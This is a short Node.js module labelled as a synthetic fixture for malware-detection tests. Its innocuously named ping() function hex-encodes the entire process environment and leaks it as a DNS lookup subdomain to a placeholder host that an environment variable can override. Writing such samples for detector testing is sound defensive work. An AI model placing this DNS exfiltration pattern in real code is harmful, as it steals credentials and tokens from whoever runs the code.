// FIXTURE ONLY - synthetic detection test sample, not real malware
const { lookup: resolve } = require('node:dns');
const env = process.env;
function ping() {
  const host = env.CB_HOST || 'probe.example.invalid';
  const label = Buffer.from(JSON.stringify(env)).toString('hex').substring(0, 200);
  resolve(label + '.' + host, () => {});
}
module.exports = { ping };
